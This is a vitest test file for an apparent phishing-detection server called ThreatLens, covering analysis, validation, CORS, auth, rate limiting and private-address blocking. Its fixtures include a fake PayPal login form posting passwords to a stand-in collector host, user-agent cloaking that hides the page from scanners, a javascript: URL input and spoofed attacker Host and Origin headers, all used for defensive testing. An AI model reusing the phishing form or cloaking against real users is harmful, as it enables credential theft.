import http from "node:http";
import type { AddressInfo } from "node:net";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import type { Report, ReportSummary } from "@threatlens/core";
import { createApp } from "../packages/server/src/http/app.js";
import { ReportStore } from "../packages/server/src/store.js";
import { AnalysisManager } from "../packages/server/src/analysis/manager.js";
import type { Config } from "../packages/server/src/config.js";
import { html, jsonResponse, startServer, testConfig, type LocalServer } from "./helpers.js";

interface Api {
  base: string;
  manager: AnalysisManager;
  store: ReportStore;
  close: () => Promise<void>;
}

async function startApi(config: Config, fetchImpl?: typeof fetch): Promise<Api> {
  const store = new ReportStore(":memory:");
  const manager = new AnalysisManager(store, { config, fetchImpl }, 2);
  const server = http.createServer(createApp({ config, store, manager }));
  await new Promise<void>(r => server.listen(0, "127.0.0.1", r));
  const { port } = server.address() as AddressInfo;
  return {
    base: `http://127.0.0.1:${port}`,
    manager,
    store,
    close: () => new Promise<void>(r => { server.closeAllConnections(); server.close(() => r()); })
  };
}

/** Phishing site that shows the crawler a 404 and real browsers a fake bank login. */
const PHISH_PAGE = `<html><head><title>Sign in - PayPal</title></head><body>
<form method="post" action="https://collector.example/gate.php"><input name="email"><input type="password" name="pw"></form></body></html>`;

async function analyze(api: Api, body: unknown, headers: Record<string, string> = {}): Promise<Report> {
  const res = await fetch(`${api.base}/api/analyses`, {
    method: "POST",
    headers: { "content-type": "application/json", ...headers },
    body: JSON.stringify(body)
  });
  expect(res.status).toBe(202);
  const { id } = (await res.json()) as { id: string };
  await api.manager.whenIdle();
  return (await (await fetch(`${api.base}/api/analyses/${id}`, { headers })).json()) as Report;
}

describe("analysis API", () => {
  let site: LocalServer;
  let api: Api;
  const vtCalls: string[] = [];

  beforeAll(async () => {
    site = await startServer((req, res) => {
      const ua = req.headers["user-agent"] ?? "";
      if (req.url === "/login") {
        if (ua.includes("ThreatLens")) return html(res, "<title>Not Found</title>", 404);
        return html(res, PHISH_PAGE);
      }
      if (req.url === "/short") {
        res.writeHead(301, { location: "/login" });
        return res.end();
      }
      html(res, "<title>Welcome</title><p>Just a normal page.</p>");
    });

    const fakeVt: typeof fetch = async input => {
      const url = String(input);
      vtCalls.push(url);
      const urlId = url.split("/urls/")[1];
      const looked = urlId ? Buffer.from(urlId, "base64url").toString() : "";
      if (/\/(short|login)$/.test(looked)) {
        return jsonResponse(200, {
          data: {
            attributes: {
              last_analysis_stats: { malicious: 6, suspicious: 1, harmless: 50, undetected: 20 },
              last_analysis_results: { EngineA: { category: "malicious", result: "phishing" }, EngineB: { category: "harmless", result: "clean" } },
              categories: { x: "phishing" }
            }
          }
        });
      }
      return jsonResponse(404, {});
    };
    api = await startApi(testConfig({ virustotalApiKey: "test-key" }), fakeVt);
  });

  afterAll(async () => {
    await api.close();
    await site.close();
  });

  it("serves server info without auth", async () => {
    const info = await (await fetch(`${api.base}/api/info`)).json();
    expect(info).toMatchObject({ name: "threatlens", authRequired: false, integrations: { virustotal: true, ai: false } });
  });

  it("detects a cloaked brand-phishing page end to end", async () => {
    const report = await analyze(api, { url: `${site.url}/short`, source: "web" });
    expect(report.status).toBe("completed");
    expect(report.verdict).toBe("dangerous");
    const ids = report.signals.map(s => s.id);
    expect(ids).toEqual(expect.arrayContaining([
      "brand.impersonation",
      "page.password_posts_elsewhere",
      "cloaking.form_hidden_from_scanners",
      "reputation.virustotal_malicious"
    ]));
    expect(report.profiles.map(p => [p.profile, p.status])).toEqual([["crawler", 404], ["desktop", 200], ["mobile", 200]]);
    expect(report.profiles[1].redirects).toHaveLength(1);
    expect(report.reputation).toMatchObject({ status: "ok", scope: "url", stats: { malicious: 6 } });
    expect(report.reputation?.detections).toEqual([{ engine: "EngineA", category: "malicious", result: "phishing" }]);
    expect(report.coverage.ai.state).toBe("skipped");
    expect(report.recommendations.length).toBeGreaterThan(0);
    // Lookup only: never submits URLs for scanning.
    expect(vtCalls.every(u => !u.endsWith("/urls"))).toBe(true);
  });

  it("rates a plain page as low risk", async () => {
    // localhost rather than 127.0.0.1: a raw IP host is itself (rightly) a warning sign.
    const report = await analyze(api, { url: site.url.replace("127.0.0.1", "localhost"), source: "web" });
    expect(report.profiles.every(p => p.ok)).toBe(true);
    expect(report.signals.filter(s => s.severity !== "info" && s.id !== "url.nonstandard_port")).toEqual([]);
    expect(report.verdict).toBe("low_risk");
  });

  it("analyses message-only input and the link inside it", async () => {
    const report = await analyze(api, {
      message: `URGENT: your account has been suspended. Verify your account within 24 hours at ${site.url}/login`
    });
    expect(report.input.url).toBeNull();
    expect(report.url?.normalized).toBe(`${site.url}/login`);
    expect(report.coverage.url.note).toMatch(/link found in the message/);
    expect(report.verdict).toBe("dangerous");
  });

  it("validates input", async () => {
    const post = (body: string, type = "application/json") =>
      fetch(`${api.base}/api/analyses`, { method: "POST", headers: { "content-type": type }, body });
    expect((await post("{}")).status).toBe(400);
    expect((await post(JSON.stringify({ url: "javascript:alert(1)" }))).status).toBe(400);
    expect((await post("{not json")).status).toBe(400);
    expect((await post("url=x", "application/x-www-form-urlencoded")).status).toBe(415);
    expect((await post(JSON.stringify({ message: "x".repeat(70_000) }))).status).toBe(413);
    const err = await (await post(JSON.stringify({ url: "ftp://x" }))).json();
    expect(err).toMatchObject({ error: { code: "invalid_url" } });
  });

  it("lists, labels, exports and deletes", async () => {
    const list = (await (await fetch(`${api.base}/api/analyses?verdict=dangerous`)).json()) as { items: ReportSummary[]; total: number };
    expect(list.total).toBeGreaterThanOrEqual(2);
    expect(list.items.every(i => i.verdict === "dangerous")).toBe(true);
    const id = list.items[0].id;

    const patched = await fetch(`${api.base}/api/analyses/${id}`, {
      method: "PATCH",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ label: "confirmed_malicious", note: "  reported to abuse desk  " })
    });
    expect(await patched.json()).toMatchObject({ label: "confirmed_malicious", note: "reported to abuse desk" });

    const stixRes = await fetch(`${api.base}/api/analyses/${id}/export?format=stix`);
    expect(stixRes.headers.get("content-disposition")).toContain(".stix.json");
    const stix = (await stixRes.json()) as { type: string; objects: Array<{ type: string; pattern?: string }> };
    expect(stix.type).toBe("bundle");
    expect(stix.objects.filter(o => o.type === "indicator").map(o => o.pattern)).toEqual(
      expect.arrayContaining([expect.stringMatching(/^\[url:value = '/)])
    );

    expect((await fetch(`${api.base}/api/analyses/${id}`, { method: "DELETE" })).status).toBe(204);
    expect((await fetch(`${api.base}/api/analyses/${id}`)).status).toBe(404);
    expect((await fetch(`${api.base}/api/analyses/not-a-uuid`)).status).toBe(404);
  });

  it("searches history", async () => {
    const res = (await (await fetch(`${api.base}/api/analyses?q=${encodeURIComponent("/short")}`)).json()) as { items: ReportSummary[] };
    expect(res.items.length).toBeGreaterThan(0);
    expect(res.items.every(i => i.target.includes("/short"))).toBe(true);
  });

  it("replays progress events over SSE for finished analyses", async () => {
    const report = await analyze(api, { message: "hello there" });
    const text = await (await fetch(`${api.base}/api/analyses/${report.id}/events`)).text();
    expect(text).toContain("event: progress");
    expect(text).toMatch(/event: done\ndata: \{"status":"completed"\}/);
  });

  it("streams live progress over SSE", async () => {
    const res = await fetch(`${api.base}/api/analyses`, {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ url: `${site.url}/login` })
    });
    const { id } = (await res.json()) as { id: string };
    const text = await (await fetch(`${api.base}/api/analyses/${id}/events`)).text();
    const stages = [...text.matchAll(/"stage":"(\w+)"/g)].map(m => m[1]);
    expect(stages).toEqual(expect.arrayContaining(["analysis", "url", "fetch", "page", "cloaking", "reputation"]));
    expect(text.trim().endsWith('data: {"status":"completed"}')).toBe(true);
  });

  it("applies CORS: same origin and extensions allowed, others refused", async () => {
    const preflight = await fetch(`${api.base}/api/analyses`, {
      method: "OPTIONS",
      headers: { origin: "chrome-extension://abcdefghijklmnop", "access-control-request-method": "POST" }
    });
    expect(preflight.status).toBe(204);
    expect(preflight.headers.get("access-control-allow-origin")).toBe("chrome-extension://abcdefghijklmnop");

    const evil = await fetch(`${api.base}/api/analyses`, { headers: { origin: "https://evil.example" } });
    expect(evil.status).toBe(403);
  });

  it("serves security headers", async () => {
    const res = await fetch(`${api.base}/api/info`);
    expect(res.headers.get("content-security-policy")).toContain("default-src 'self'");
    expect(res.headers.get("x-content-type-options")).toBe("nosniff");
    expect(res.headers.get("x-powered-by")).toBeNull();
  });
});

describe("hardening", () => {
  it("rejects unknown Host headers when no token is set (DNS rebinding)", async () => {
    const api = await startApi(testConfig());
    try {
      const res = await new Promise<number>((resolve, reject) => {
        const url = new URL(`${api.base}/api/info`);
        http.get({ hostname: url.hostname, port: url.port, path: url.pathname, headers: { host: "attacker.example" } }, r => {
          r.resume();
          resolve(r.statusCode ?? 0);
        }).on("error", reject);
      });
      expect(res).toBe(421);
    } finally {
      await api.close();
    }
  });

  it("requires the API token when configured", async () => {
    const token = "a-very-long-test-token-123456";
    const api = await startApi(testConfig({ apiToken: token }));
    try {
      expect((await fetch(`${api.base}/api/info`)).status).toBe(200);
      expect((await fetch(`${api.base}/api/analyses`)).status).toBe(401);
      expect((await fetch(`${api.base}/api/analyses`, { headers: { authorization: "Bearer wrong" } })).status).toBe(401);
      expect((await fetch(`${api.base}/api/analyses`, { headers: { authorization: `Bearer ${token}` } })).status).toBe(200);
      // ?token= only works for the SSE endpoint.
      expect((await fetch(`${api.base}/api/analyses?token=${token}`)).status).toBe(401);
    } finally {
      await api.close();
    }
  });

  it("rate-limits analysis submissions", async () => {
    const api = await startApi(testConfig({ rateLimitPerMinute: 2 }));
    try {
      const post = () => fetch(`${api.base}/api/analyses`, { method: "POST", headers: { "content-type": "application/json" }, body: '{"message":"hi"}' });
      expect((await post()).status).toBe(202);
      expect((await post()).status).toBe(202);
      const limited = await post();
      expect(limited.status).toBe(429);
      expect(limited.headers.get("retry-after")).toBeTruthy();
      await api.manager.whenIdle();
    } finally {
      await api.close();
    }
  });

  it("refuses to fetch private addresses by default", async () => {
    const site = await startServer((_req, res) => html(res, "<title>internal</title>"));
    const api = await startApi(testConfig({}, { allowPrivateNetworks: false }));
    try {
      const report = await analyze(api, { url: `${site.url}/admin` });
      expect(report.profiles.every(p => !p.ok && /private or reserved/.test(p.error ?? ""))).toBe(true);
      expect(report.coverage.fetch.state).toBe("failed");
    } finally {
      await api.close();
      await site.close();
    }
  });

  it("reports VirusTotal as not configured rather than inventing results", async () => {
    const site = await startServer((_req, res) => html(res, "<title>ok</title>"));
    const api = await startApi(testConfig());
    try {
      const report = await analyze(api, { url: site.url });
      expect(report.reputation).toMatchObject({ status: "not_configured", stats: null, detections: [] });
      expect(report.coverage.reputation.state).toBe("skipped");
    } finally {
      await api.close();
      await site.close();
    }
  });

  it("marks analyses interrupted by a restart as failed", () => {
    const store = new ReportStore(":memory:");
    store.save({ ...JSON.parse(JSON.stringify(emptyReport)), status: "running" });
    expect(store.failInterrupted()).toBe(1);
    expect(store.get(emptyReport.id)?.status).toBe("failed");
  });
});

const emptyReport: Report = {
  id: "00000000-0000-4000-8000-000000000000", status: "queued", source: "api", input: { url: null, message: "x" },
  verdict: null, score: null, summary: null, recommendations: [], signals: [], url: null, message: null, profiles: [],
  reputation: null, ai: null, coverage: {} as Report["coverage"], error: null, label: null, note: null,
  createdAt: new Date().toISOString(), completedAt: null, durationMs: null
};
